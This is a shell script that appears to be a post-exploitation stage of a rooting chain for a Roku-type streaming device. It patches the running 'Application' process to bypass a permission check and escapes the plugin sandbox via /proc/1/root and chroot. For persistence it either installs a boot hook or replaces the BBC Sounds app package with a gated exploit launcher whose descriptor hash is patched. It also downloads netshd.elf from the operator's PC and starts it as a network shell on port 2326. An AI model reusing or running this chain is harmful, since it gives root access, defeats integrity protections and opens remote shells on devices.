#!/tmp/own/busybox sh
# patchonly.sh: run after patch6 has unlocked the real rootfs view.
# The PC-free launcher execs the chain with an empty environment, so set a
# full PATH (busybox ash's fallback may lack /usr/sbin) for every helper.
PATH=/bin:/usr/bin:/usr/sbin:/sbin
export PATH
BB=/tmp/own/busybox
# Persistent progress markers in the plugin's persist: mount (survive a
# watchdog reset; read /tmp/plugin/*/persist:/chain.step after reboot).
STEP=/persist:/chain.step
mark() { echo "patchonly: $*" >> "$STEP" 2>/dev/null; }
P=$$
N=0
APP=""
while [ $N -lt 12 ] && [ -n "$P" ] && [ "$P" != 0 ]; do
  C=$($BB cat /proc/$P/comm 2>/dev/null)
  if [ -z "$C" ]; then APP=$P; break; fi
  case "$C" in Application*) APP=$P; break;; esac
  PP=$($BB awk '{print $4}' /proc/$P/stat 2>/dev/null)
  [ "$PP" = "$P" ] && break
  P=$PP
  N=$((N+1))
done
echo "APP=$APP"
mark "start APP=$APP"
$BB chmod 755 /tmp/own/patch6
# Only the AuthToken::hasPerm bypass (patch1). The second libSecurity patch
# (0x7c974) depends on a random side-page slot in patch6 and crashes
# Application when applied -> watchdog reboot; the PC flow always skipped it.
/tmp/own/patch6 $APP 0x4174a 0x2501ead8 0x2500ead8 &
mark "patch6 launched"
$BB sleep 22
mark "sleep done"
echo "PATCH-DONE"

# Canonical store files live in real /nvram/appstore (seen via /proc/1/root
# after patch6); setup.sh copies the executables/runtime to exec /tmp/appstore
# and starts the daemon.
DATA=/proc/1/root/nvram/appstore
if [ ! -d /proc/1 ]; then
  $BB mkdir -p /proc
  $BB mount -t proc proc /proc 2>/dev/null
fi

# PC-free run: keep the on-device launcher/root-shell logs for inspection.
$BB mkdir -p "$DATA/run" 2>/dev/null
for f in launcher.log root.log mtbl.log; do
  [ -f "/tmp/own/$f" ] && $BB cp -f "/tmp/own/$f" "$DATA/run/$f" 2>/dev/null
done

# No command shell CGI is exposed by the store daemon: apps run on this
# device and can reach 127.0.0.1:18080.  Drop any legacy rootcmd/pocarm.
STORE_RT=/proc/1/root/tmp/appstore
DATA_WWW="$DATA/www"
$BB rm -f "$DATA_WWW/cgi-bin/rootcmd" "$DATA_WWW/cgi-bin/pocarm" \
    "$STORE_RT/www/cgi-bin/rootcmd" "$STORE_RT/www/cgi-bin/pocarm" 2>/dev/null

# --- local-page flag for BBC Sounds (persist:/poc_local) --------------------
# The wrapper checks ReadAsciiFile("persist:/poc_local") = "1": the file must
# hold exactly "1", with NO trailing newline (that was the earlier failure).
# This is an internal root script only (no CGI).
$BB cat > "$DATA/pocarm.sh" <<'EOF'
BB=${1:-/tmp/appstore/bin/busybox}
MODE=${2:-status}
T=$($BB mktemp -d /tmp/pocarm.XXXXXX 2>/dev/null) || T=/tmp/pocarm.$$
$BB mkdir -p "$T"
: > "$T/m"
for f in /proc/self/mountinfo /proc/1/root/proc/self/mountinfo; do
  [ -r "$f" ] && $BB awk '$5 ~ /persist:/ {print $5}' "$f" >> "$T/m" 2>/dev/null
done
$BB ls -d /tmp/plugin/*/persist: /proc/1/root/tmp/plugin/*/persist: 2>/dev/null >> "$T/m"
$BB sort -u "$T/m" > "$T/c"
BBC=""
while IFS= read -r d; do
  [ -n "$d" ] && [ -d "$d" ] || continue
  own=""
  for m in "$d/../pkg:/manifest" "${d%/persist:}/pkg:/manifest"; do
    [ -f "$m" ] || continue
    own=$($BB sed -n 's/^title=//p' "$m" 2>/dev/null | $BB head -1)
    break
  done
  w=n
  if ( : > "$d/.poc_probe" ) 2>/dev/null; then w=y; $BB rm -f "$d/.poc_probe"; fi
  echo "cand $d owner=[$own] writable=$w"
  case "$own" in *"BBC Sounds"*) BBC=$d ;; esac
done < "$T/c"
if [ -z "$BBC" ] && [ -d /persist: ]; then BBC=/persist:; fi
echo "target=$BBC mode=$MODE"
case "$MODE" in
  arm)
    [ -n "$BBC" ] || { $BB rm -rf "$T"; exit 1; }
    $BB printf 1 > "$BBC/poc_local" || { $BB rm -rf "$T"; exit 1; }
    echo "readback=[$($BB cat "$BBC/poc_local" 2>/dev/null)]" ;;
  disarm)
    [ -n "$BBC" ] && $BB rm -f "$BBC/poc_local"
    echo "removed" ;;
esac
$BB rm -rf "$T"
EOF
$BB chmod 644 "$DATA/pocarm.sh" 2>/dev/null

# --- persistence: selected method (bootHook default, gated backup) ----------
# persistence.method comes from config.jsonc via deploy.sh -> restore.sh and
# is uploaded as /tmp/own/persist_method. The RootKu boot hook is the default;
# the gated BBC Sounds wrapper is only staged/armed when asked for.
PERSIST_METHOD="bootHook"
if [ -f /tmp/own/persist_method ]; then
  PERSIST_METHOD=$($BB head -n 1 /tmp/own/persist_method 2>/dev/null | $BB tr -d '\r\n ')
fi
case "$PERSIST_METHOD" in
  gated|gatedPackage|bbcSounds|sounds) PERSIST_METHOD=gated ;;
  *) PERSIST_METHOD=bootHook ;;
esac
echo "== persistence: method $PERSIST_METHOD"

# Gated BBC Sounds package (backup method): the PC deploy uploads the package
# built by webview/tools/build_pkg.py. Staging it makes BBC Sounds the PC-free
# reroot wrapper after the next boot: main.brs serves pkg:/html/poc.html when
# persist:/poc_local is "1", and that page execs /pkg:/lib/launcher (no PC or
# DNS needed). desc-patched.gz makes the boot sync keep this zip instead of
# re-downloading stock.
if [ "$PERSIST_METHOD" = gated ]; then
  if [ -f /tmp/own/581836-gated.zip ]; then
    $BB mkdir -p /proc/1/root/nvram/plugins 2>/dev/null
    Z=/proc/1/root/nvram/plugins/581836.zip
    # Atomic replace: the running BBC Sounds wrapper is still mounted from the
    # old zip through dm-auth, which verifies the file's current bytes on every
    # read.  Writing the zip in place (cp -f) changes the bytes under that live
    # Merkle mapping, so the next plugin scan fails with "root dm-auth:
    # corrupted ... marked for deletion" and the reboot deletes the zip ("can't
    # open app").  A rename swaps in a new inode and leaves the running mount's
    # old inode intact; the next mount reads the new file cleanly.
    if $BB cmp -s /tmp/own/581836-gated.zip "$Z" 2>/dev/null; then
      echo "== persistence: gated BBC Sounds package already staged"
      $BB sh "$DATA/pocarm.sh" "$BB" arm
    elif $BB cp -f /tmp/own/581836-gated.zip "$Z.new" 2>/dev/null; then
      $BB chown 501:501 "$Z.new" 2>/dev/null
      $BB chmod 600 "$Z.new" 2>/dev/null
      if $BB mv -f "$Z.new" "$Z" 2>/dev/null; then
        echo "== persistence: staged gated BBC Sounds package (atomic)"
        if [ -f /tmp/own/desc-patched.gz ]; then
          # Fallback seed only: the live /nvram/desc_cache.json.gz is patched on
          # device by store setup.sh (match_desc_cache) so it keeps the device's
          # current catalog version instead of being replaced by an old snapshot.
          $BB cp -f /tmp/own/desc-patched.gz /proc/1/root/nvram/appstore/desc-patched.gz 2>/dev/null
        fi
        $BB sh "$DATA/pocarm.sh" "$BB" arm
      else
        $BB rm -f "$Z.new" 2>/dev/null
        echo "!! persistence: could not stage gated BBC Sounds package"
      fi
    else
      echo "!! persistence: could not stage gated BBC Sounds package"
    fi
  else
    echo "!! persistence: gated method selected but /tmp/own/581836-gated.zip is missing"
  fi
else
  echo "== persistence: bootHook selected (gated BBC Sounds backup not staged)"
  [ -f "$DATA/pocarm.sh" ] && $BB sh "$DATA/pocarm.sh" "$BB" disarm >/dev/null 2>&1
fi
# The descriptor cache is NOT overwritten here: store setup.sh patches the
# live /nvram/desc_cache.json.gz on the fly (only the 581836 record's
# sha256/sz are changed to the installed gated zip), so it stays compatible
# with whatever catalog version the device currently has.

# PC IP: env override, then what root_patch.py left at /nvram/tmp/pc_ip, then
# the DNS server we were handed (the PC while the hijack is up).
POC_PC=${POC_PC:-$(cat /nvram/tmp/pc_ip 2>/dev/null)}
POC_PC=${POC_PC:-$(sed -n 's/^nameserver //p' /etc/resolv.conf 2>/dev/null | head -n 1)}
# Controlled from the PC: while http://$POC_PC:8898/local_on exists, arm the
# local exploit page (gated backup method only).  Remove it to disarm.
if [ "$PERSIST_METHOD" = gated ] && [ -n "$POC_PC" ] && \
   $BB wget -q -O /tmp/poc_local_on "http://$POC_PC:8898/local_on" 2>/dev/null; then
  $BB sh "$DATA/pocarm.sh" "$BB" arm
fi

# --- store install/restart --------------------------------------------------
if [ -f /tmp/own/store.zip ]; then
  $BB mkdir -p "$DATA"
  $BB unzip -o -q /tmp/own/store.zip -d "$DATA"
fi
SANDBOX_GONE=0
if [ -f "$DATA/setup.sh" ]; then
  # Run setup.sh DETACHED in the real root namespace + root cgroup.  The dev
  # channel install closes the chain app (ECP Home), which tears down this
  # plugin sandbox: /tmp/own and /proc/1/root disappear.  setup.sh must
  # survive that, and its log must stay readable (open fd 3 below).
  mark "pre-setup"
  $BB mkdir -p "$DATA/run" /proc/1/root/tmp/own 2>/dev/null
  $BB cp -f /tmp/own/busybox /proc/1/root/tmp/own/busybox 2>/dev/null
  $BB cp -f /tmp/own/patch6 /proc/1/root/tmp/own/patch6 2>/dev/null
  $BB chmod 755 /proc/1/root/tmp/own/busybox /proc/1/root/tmp/own/patch6 2>/dev/null
  SLOG=$DATA/run/setup.log
  : > "$SLOG" 2>/dev/null
  # No boot-hook audit here: it is slow and can outlive the root session.
  # setsid: setup.sh must survive Application restarting (dev-installer
  # flags) and the chain app closing (install_store presses Home), which tear
  # down the plugin sandbox's session/process group.
  $BB chroot /proc/1/root /bin/busybox setsid /bin/busybox sh -c \
    'echo $$ > /dev/cgroup/memory/cgroup.procs 2>/dev/null; echo $$ > /dev/cgroup/cpu/cgroup.procs 2>/dev/null; AUDIT_NVRAM_HOOKS=0; export AUDIT_NVRAM_HOOKS; PATH=/bin:/usr/bin:/usr/sbin:/sbin; export PATH; exec /tmp/own/busybox sh /nvram/appstore/setup.sh' \
    >> "$SLOG" 2>&1 < /dev/null &
  SPID=$!
  exec 3< "$SLOG"
  # Stream setup.sh's log while this sandbox is alive: the dev-installer setup
  # may restart Application, which kills the root shell before setup.sh ends.
  # Once the sandbox disappears (busybox gone), stop polling and use wait +
  # the open fd 3 to print the rest.
  _lines=0
  while kill -0 "$SPID" 2>/dev/null; do
    if [ -x "$BB" ] && [ -f "$SLOG" ]; then
      _cur=$($BB wc -l < "$SLOG" 2>/dev/null | $BB awk '{print $1}')
      if [ -n "$_cur" ] && [ "$_cur" -gt "$_lines" ]; then
        $BB sed -n "$((_lines + 1)),${_cur}p" "$SLOG" 2>/dev/null
        _lines=$_cur
      fi
    fi
    [ -x "$BB" ] || break
    $BB usleep 200000 2>/dev/null || $BB sleep 1
  done
  # wait is a shell builtin and fd 3 stays valid after the sandbox is torn
  # down, so collect the full log even if the app close removed /proc/1/root.
  wait "$SPID"
  if [ ! -x "$BB" ] || [ ! -d "$DATA" ]; then
    SANDBOX_GONE=1
    echo "=== SANDBOX-GONE"
  fi
  _i=0
  while [ "$_i" -lt "$_lines" ] && IFS= read -r _line <&3; do _i=$((_i + 1)); done
  while IFS= read -r _line <&3; do printf '%s\n' "$_line"; done
  exec 3<&-
  mark "post-setup"
else
  echo "store: not installed"
fi
if [ "$SANDBOX_GONE" = 1 ]; then
  echo "=== RECON-DONE"
  exit 0
fi
# setup.sh recreated the runtime from $DATA/www; keep the CGIs out.
$BB rm -f "$DATA_WWW/cgi-bin/rootcmd" "$DATA_WWW/cgi-bin/pocarm" \
    "$STORE_RT/www/cgi-bin/rootcmd" "$STORE_RT/www/cgi-bin/pocarm" 2>/dev/null

# Best-effort interactive pty shell in this app's namespace.
$BB mkdir -p /tmp/ptsnew
$BB mount -t devpts -o newinstance,ptmxmode=0666 devpts /tmp/ptsnew 2>/dev/null
# PC IP: env override, then what root_patch.py left at /nvram/tmp/pc_ip, then
# the DNS server we were handed (the PC while the hijack is up).
POC_PC=${POC_PC:-$(cat /nvram/tmp/pc_ip 2>/dev/null)}
POC_PC=${POC_PC:-$(sed -n 's/^nameserver //p' /etc/resolv.conf 2>/dev/null | head -n 1)}
if [ ! -f /tmp/own/netshd2 ] && [ -n "$POC_PC" ]; then
  $BB wget -q -O /tmp/own/netshd2 "http://$POC_PC:8898/netshd.elf" 2>/dev/null
fi
NS=""
for n in /tmp/own/netshd2 /proc/1/root/nvram/tools/netshd; do
  [ -f "$n" ] || continue
  if $BB cp -f "$n" /tmp/own/netshd-root 2>/dev/null; then NS=$n; break; fi
done
$BB chmod 755 /tmp/own/netshd-root 2>/dev/null
[ -n "$NS" ] && ( /tmp/own/netshd-root 2326 >/dev/null 2>&1 & )
$BB sleep 1
if [ -d "$DATA/run" ]; then
  {
    echo "uid=$($BB id)"
    echo "netshd_src=$NS"
    echo "rootcmd=$([ -e "$STORE_RT/www/cgi-bin/rootcmd" ] && echo yes || echo no)"
    echo "pocarm=$($BB sh "$DATA/pocarm.sh" "$BB" status 2>&1 | $BB tr '\n' ' ')"
    echo "listen=$($BB netstat -lnt 2>/dev/null | $BB grep -E ':(2326|18080) ' | $BB tr '\n' ' ')"
  } > "$DATA/run/switch.status" 2>&1
fi

for f in launcher.log root.log mtbl.log; do
  [ -f "/tmp/own/$f" ] && $BB cp -f "/tmp/own/$f" "$DATA/run/$f" 2>/dev/null
done

echo "=== RECON-DONE"
